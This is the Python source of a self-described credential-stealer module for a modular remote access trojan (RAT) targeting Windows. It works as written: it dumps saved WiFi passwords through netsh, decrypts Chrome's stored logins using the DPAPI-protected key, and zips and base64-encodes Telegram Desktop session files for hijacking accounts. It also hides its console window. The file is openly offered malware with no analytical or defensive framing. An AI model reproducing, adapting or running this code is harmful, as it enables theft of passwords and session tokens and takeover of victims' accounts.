# Collector Module - Data Stealing
# Modular RAT component

import subprocess
import sys
import os
import base64
import tempfile
import shutil
import sqlite3
import json
import re
import zipfile
import uuid
import socket
import platform
import winreg
from datetime import datetime

def exec_cmd(cmd):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, 
                               encoding='cp866', errors='ignore', creationflags=0x08000000)
        return result.stdout + result.stderr
    except:
        return ""

def get_sysinfo():
    """Collect system information"""
    info = {
        "hostname": socket.gethostname(),
        "ip": socket.gethostbyname(socket.gethostname()),
        "os": platform.platform(),
        "user": os.environ.get('USERNAME', ''),
        "computer": os.environ.get('COMPUTERNAME', '')
    }
    return info

def steal_wifi():
    """Steal WiFi passwords"""
    result = "=== WIFI PASSWORDS ===\n"
    try:
        out = exec_cmd("netsh wlan show profiles")
        profiles = re.findall(r'(?:All User Profile|Профиль всех пользователей)\s*:\s*(.+)', out)
        for p in profiles:
            p = p.strip()
            pwd_out = exec_cmd(f'netsh wlan show profile "{p}" key=clear')
            m = re.search(r'(?:Key Content|Содержимое ключа)\s*:\s*(.+)', pwd_out)
            result += f"{p}: {m.group(1).strip() if m else 'N/A'}\n"
    except Exception as e:
        result += f"Error: {e}\n"
    return result

def steal_chrome():
    """Steal Chrome passwords"""
    result = "=== CHROME ===\n"
    try:
        base = os.path.join(os.environ.get('LOCALAPPDATA', ''), 'Google', 'Chrome', 'User Data')
        local_state = os.path.join(base, 'Local State')
        if not os.path.exists(local_state):
            return result + "Not found\n"
        
        # Get encryption key
        with open(local_state, 'r', encoding='utf-8') as f:
            data = json.load(f)
        key_b64 = data['os_crypt']['encrypted_key']
        key_enc = base64.b64decode(key_b64)[5:]
        
        try:
            import win32crypt
            key = win32crypt.CryptUnprotectData(key_enc, None, None, None, 0)[1]
        except:
            return result + "Cannot decrypt (need pywin32)\n"
        
        temp = os.path.join(tempfile.gettempdir(), f"ch_{uuid.uuid4().hex[:6]}")
        os.makedirs(temp, exist_ok=True)
        
        count = 0
        for profile in ['Default'] + [f'Profile {i}' for i in range(1, 5)]:
            db_path = os.path.join(base, profile, 'Login Data')
            if not os.path.exists(db_path):
                continue
            
            tmp_db = os.path.join(temp, f'login{count}.db')
            shutil.copy2(db_path, tmp_db)
            
            conn = sqlite3.connect(tmp_db)
            cursor = conn.execute('SELECT origin_url, username_value, password_value FROM logins')
            for url, user, pwd in cursor:
                if user and pwd:
                    try:
                        from Cryptodome.Cipher import AES
                        cipher = AES.new(key, AES.MODE_GCM, nonce=pwd[3:15])
                        decrypted = cipher.decrypt_and_verify(pwd[15:-16], pwd[-16:]).decode()
                        result += f"{url}\n{user} : {decrypted}\n\n"
                        count += 1
                    except:
                        pass
            conn.close()
        
        shutil.rmtree(temp, ignore_errors=True)
        result += f"Total: {count}\n"
    except Exception as e:
        result += f"Error: {e}\n"
    return result

def steal_telegram():
    """Steal Telegram tdata"""
    try:
        # Find tdata
        tdata = os.path.join(os.environ.get('APPDATA', ''), 'Telegram Desktop', 'tdata')
        if not os.path.isdir(tdata):
            return {"error": "Telegram not found"}
        
        temp = os.path.join(tempfile.gettempdir(), f"tg_{uuid.uuid4().hex[:6]}")
        os.makedirs(temp, exist_ok=True)
        
        files = []
        for item in os.listdir(tdata):
            if item in ['key_datas', 'key_data'] or (len(item) == 16 and item.isalnum()) or (len(item) == 17 and item[:-1].isalnum()):
                src = os.path.join(tdata, item)
                dst = os.path.join(temp, item)
                try:
                    if os.path.isfile(src):
                        shutil.copy2(src, dst)
                    else:
                        shutil.copytree(src, dst)
                    files.append(item)
                except:
                    pass
        
        if not files:
            return {"error": "No session files"}
        
        zip_path = os.path.join(temp, "tdata.zip")
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
            for f in files:
                fp = os.path.join(temp, f)
                if os.path.isfile(fp):
                    zf.write(fp, f"tdata/{f}")
                else:
                    for root, _, fls in os.walk(fp):
                        for fl in fls:
                            full = os.path.join(root, fl)
                            zf.write(full, os.path.join("tdata", f, os.path.relpath(full, fp)))
        
        with open(zip_path, 'rb') as f:
            data = base64.b64encode(f.read()).decode()
        size = os.path.getsize(zip_path)
        shutil.rmtree(temp, ignore_errors=True)
        
        return {"data": data, "files": files, "size": size}
    except Exception as e:
        return {"error": str(e)}

def run_stealer():
    """Run full stealer"""
    report = f"=== STEALER REPORT ===\nTime: {datetime.now()}\n\n"
    report += json.dumps(get_sysinfo(), indent=2) + "\n\n"
    report += steal_wifi() + "\n"
    report += steal_chrome() + "\n"
    return {"data": report}

# CLI entry point
if __name__ == "__main__":
    if len(sys.argv) > 1:
        action = sys.argv[1]
        if action == "--sysinfo":
            print(json.dumps(get_sysinfo()))
        elif action == "--wifi":
            print(steal_wifi())
        elif action == "--chrome":
            print(steal_chrome())
        elif action == "--telegram":
            print(json.dumps(steal_telegram()))
        elif action == "--all":
            print(json.dumps(run_stealer()))
